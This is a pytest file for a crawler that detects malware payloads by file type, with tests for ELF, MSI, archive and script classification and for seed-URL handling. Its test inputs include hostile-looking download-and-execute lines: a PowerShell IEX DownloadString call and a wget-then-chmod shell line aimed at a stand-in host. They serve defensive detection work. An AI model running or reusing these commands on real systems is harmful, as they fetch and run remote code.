# Payload detection for each file type, with small harmless files (no malware),
# plus which seed URLs are fetched directly.
import importlib
import logging
import os
import sys

import pytest
import yaml

CRAWLER_DIR = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, CRAWLER_DIR)

from processing import payload_processing  # noqa: E402

ELF = b"\x7fELF\x02\x01\x01" + b"\x00" * 9 + b"\x02\x00\x3e\x00" + b"\x00" * 100


@pytest.fixture
def proc(tmp_path):
    with open(os.path.join(CRAWLER_DIR, "config.yml")) as f:
        cfg = yaml.safe_load(f)
    cfg["crawler"]["download_dir"] = str(tmp_path) + "/"
    cfg["crawler"]["save_payload_content"] = False
    return payload_processing.PayloadProcessing(cfg, logging.getLogger("t"))


def test_elf_is_detected(proc):
    # The config says "ELF 64"; libmagic's lowercased text says "elf 64-bit".
    assert "elf 64-bit" in proc.process("http://h.test/bins/x86", ELF)["matches"]


@pytest.mark.parametrize("described", [
    "Composite Document File V2 Document, Little Endian, Os: Windows, MSI Installer",
    "RAR archive data, v5", "7-zip archive data, version 0.4", "gzip compressed data",
    "ISO 9660 CD-ROM filesystem data", "MS Windows shortcut, Item id list present",
    "Java archive data (JAR)"])
def test_other_types_by_libmagic_text(proc, monkeypatch, described):
    monkeypatch.setattr(payload_processing.magic, "from_buffer", lambda c: described)
    assert proc.process("http://h.test/f", b"x")["matches"] == described.lower()


def test_msi_is_not_mistaken_for_office(proc, monkeypatch):
    monkeypatch.setattr(payload_processing.magic, "from_buffer",
                        lambda c: "Composite Document File V2, Name of Creating Application: Microsoft, MSI Installer")
    assert proc._kind(payload_processing.magic.from_buffer(b"").lower())[0] == "MSI"


@pytest.mark.parametrize("url,body,kind", [
    ("http://h.test/a.ps1", b"$c=New-Object Net.WebClient; IEX $c.DownloadString('http://x/a')", "ps1"),
    ("http://h.test/a.js", b"var s=new ActiveXObject('WScript.Shell'); s.Run('cmd');", "js"),
    ("http://h.test/a.vbs", b"Set o = CreateObject(\"WScript.Shell\")", "vbs"),
    ("http://h.test/a.hta", b"<script>new ActiveXObject('WScript.Shell')</script>", "hta"),
    ("http://h.test/a.bat", b"@echo off\r\npowershell -w hidden -c calc", "bat"),
    ("http://h.test/x", b"#!/bin/sh\ncd /tmp; wget http://x/a; chmod +x a\n", "sh"),
])
def test_scripts_with_markers(proc, url, body, kind):
    result = proc.process(url, body)
    assert result["matches"].startswith(kind + " script (")


@pytest.mark.parametrize("url,body", [
    ("http://h.test/jquery.js", b"if(window.ActiveXObject){x=new ActiveXObject('Microsoft.XMLHTTP')}"),
    ("http://h.test/a.ps1", b"# complexity check\nWrite-Host 'hello'"),
    ("http://h.test/readme.txt", b"wget http://x/a"),  # not a script extension
    ("http://h.test/build.sh", b"#!/bin/sh\nmake all\n"),
])
def test_text_without_markers_is_not_a_payload(proc, url, body):
    assert proc.process(url, body) == {}


@pytest.fixture
def sc(monkeypatch):
    monkeypatch.chdir(CRAWLER_DIR)
    return importlib.import_module("subcrawl")


@pytest.mark.parametrize("url,expected", [
    ("http://h.test/bins/x86", True), ("http://h.test/a/setup.msi", True),
    ("http://h.test/dl.php?id=1", True), ("http://h.test/a/", False), ("http://h.test", False),
    ("http://h.test/", False)])
def test_which_seeds_name_a_file(sc, url, expected):
    assert sc.has_resource(url) is expected


def test_trim_cuts_only_the_path(sc):
    assert sc.remove_url_resource("http://arm.example.test/x/arm?a=1") == "http://arm.example.test/x/"
